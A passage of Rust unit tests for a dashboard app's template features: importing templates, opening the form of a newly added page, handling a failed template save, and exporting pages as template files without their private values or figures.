        choose(&mut m, now, Ok(typed_in()));
        sent(&mut m);
        added(&mut m, now);
        m.finish(Ok(Outcome::Forgotten), now);
        assert_eq!(m.add.imported, ["weather/1", "notes/1"]);
        assert_eq!(m.add.left_out.len(), 1);
        assert_eq!(m.add.templates.len(), hub_templates::built_in().len() + 2);
        assert!(m.add.templates[0].id == "usage-limits/1" && !m.add.open);
        assert!(matches!(m.save_template_due(), Some(Op::SaveTemplate { .. })));
    }

    #[test]
    fn the_page_editor_has_an_imported_templates_form() {
        let (mut m, now) = keeps(vec![weather()]);
        let mut p = page("w", Source::Helper);
        p.template = Some("weather/1".into());
        m.finish(Ok(Outcome::Refreshed(Some(refresh(vec![p])))), now);
        m.begin_edit("w", now);
        assert_eq!(
            m.edit.as_ref().unwrap().form.as_ref().unwrap().template.name,
            "Weather"
        );
    }

    /// Adds a page from a different Weather than the one kept, if there is one, on a hub that has it at once.
    fn added_and_open(templates: impl IntoIterator<Item = Box<Imported>>) -> (Model, Instant) {
        let (mut m, now) = keeps(templates);
        choose(&mut m, now, Ok(other_weather()));
        m.replace_template();
        let made = sent(&mut m).remove(0);
        let mut p = page("w", made.source);
        (p.title, p.kind, p.feed) = (made.title, made.kind, made.feed);
        (p.template, p.settings) = (made.template, made.settings);
        let refresh = Some(refresh(vec![p]));
        m.finish(
            Ok(Outcome::Added {
                refresh,
                failed: None,
            }),
            now,
        );
        (m, now)
    }

    #[test]
    fn a_page_just_added_opens_with_the_form_of_the_file_it_came_from() {
        for templates in [vec![], vec![weather()]] {
            let (m, _) = added_and_open(templates);
            let e = m.edit.as_ref().expect("the new page is open");
            assert_eq!(e.id, "w");
            assert_eq!(e.form.as_ref().unwrap().template, other_weather().template);
            assert!(!e.is_changed());
        }
    }

    #[test]
    fn the_open_page_lets_go_of_a_form_that_couldnt_be_kept() {
        for templates in [vec![], vec![weather()]] {
            let (mut m, now) = added_and_open(templates);
            m.save_template_due().unwrap();
            m.finish(Err(Failure::File("the disk is full".into())), now);
            let e = m.edit.as_ref().unwrap();
            assert!(e.form.is_none(), "neither its own nor the older one's");
            assert!(!e.is_changed() && !e.holds_changes());
            assert_eq!(e.template_id(), Some("weather/1"));
            // A check of the hub doesn't bring it back.
            let pages = m.pages().to_vec();
            m.finish(Ok(Outcome::Refreshed(Some(refresh(pages)))), now);
            assert!(m.edit.as_ref().unwrap().form.is_none());
            // The rest of the page can still be saved, without any answers.
            m.edit.as_mut().unwrap().title.set("Rain");
            let Some(Op::SaveEdit { change, .. }) = m.save_edit(now) else {
                panic!("saves")
            };
            assert_eq!(change.title.as_deref(), Some("Rain"));
            assert!(change.settings.is_none());
        }
    }

    /// A page made from the weather template, with figures and an answer that must stay here.
    fn private_page() -> PageView {
        let mut p = with_content(
            page("w", Source::Helper),
            DataQuality::ProviderReported,
            "2026-11-10T19:59:00Z",
            json!({ "value": 987.25, "unit": "SECRET-UNIT", "caption": "SECRET-CAPTION" }),
        );
        p.content.as_mut().unwrap().note = Some("SECRET-NOTE".into());
        p.title = "Weather".into();
        p.kind = "big_number".into();
        p.feed = Some("weather".into());
        p.template = Some("weather/1".into());
        p.settings = json!({ "town": "SECRET-TOWN" }).as_object().cloned();
        p
    }

    #[test]
    fn an_export_has_no_figures_or_answers() {
        // With the template it was made from, and on a computer that doesn't have that.
        for templates in [vec![weather()], vec![]] {
            let (mut m, now) = keeps(templates);
            m.finish(Ok(Outcome::Refreshed(Some(refresh(vec![private_page()])))), now);
            let json = m.export_json("w").unwrap();
            assert!(!json.contains("SECRET") && !json.contains("987"), "{json}");
            assert!(json.contains("weather") && json.contains("sample"), "{json}");
        }
    }

    #[test]
    fn an_export_is_saved_where_it_was_asked_for() {
        let (mut m, now) = keeps(vec![]);
        m.finish(Ok(Outcome::Refreshed(Some(refresh(vec![private_page()])))), now);
        let op = m.pick(Picked::Export("w.json".into(), "w".into()));
        assert!(matches!(op, Some(Op::SaveExport { path, .. }) if path == *"w.json"));
        assert_eq!(m.busy, Some(Busy::Exporting));
        m.finish(Ok(Outcome::Exported("w.json".into())), now);
        let n = m.notice.as_ref().unwrap();
        assert_eq!((n.tone, n.title.as_str()), (Tone::Done, "Template file saved"));
    }

    #[test]
    fn a_file_that_isnt_as_it_was_described_isnt_saved() {
        let (mut m, now) = keeps(vec![weather()]);
        m.finish(Ok(Outcome::Refreshed(Some(refresh(vec![private_page()])))), now);
        m.describe_export("w").unwrap();
        // Something else is running when the place is chosen, and the template is replaced meanwhile by one
        // that makes no page of this kind: the file would hold the page's own title.
        m.busy = Some(Busy::Refreshing);
        assert!(m.pick(Picked::Export("w.json".into(), "w".into())).is_none());
        let mine = m.add.templates.iter_mut().find(|t| t.id == "weather/1").unwrap();
        mine.pages[0].kind = "list".into();
        m.busy = None;
        assert!(m.take_picked().is_none() && m.busy.is_none());
        assert_eq!(m.notice.as_ref().unwrap().title, "The template file wasn't saved");
        // Described again as it is now, it is.
        m.describe_export("w").unwrap();
        assert!(m.pick(Picked::Export("w.json".into(), "w".into())).is_some());
    }

    #[test]
    fn a_page_that_has_gone_isnt_exported() {
        let (mut m, _) = connected(vec![]);
        assert!(m.export_json("w").is_err());
        assert!(m.pick(Picked::Export("w.json".into(), "w".into())).is_none());
        assert_eq!(m.notice.as_ref().unwrap().title, "The template file wasn't saved");
    }
}
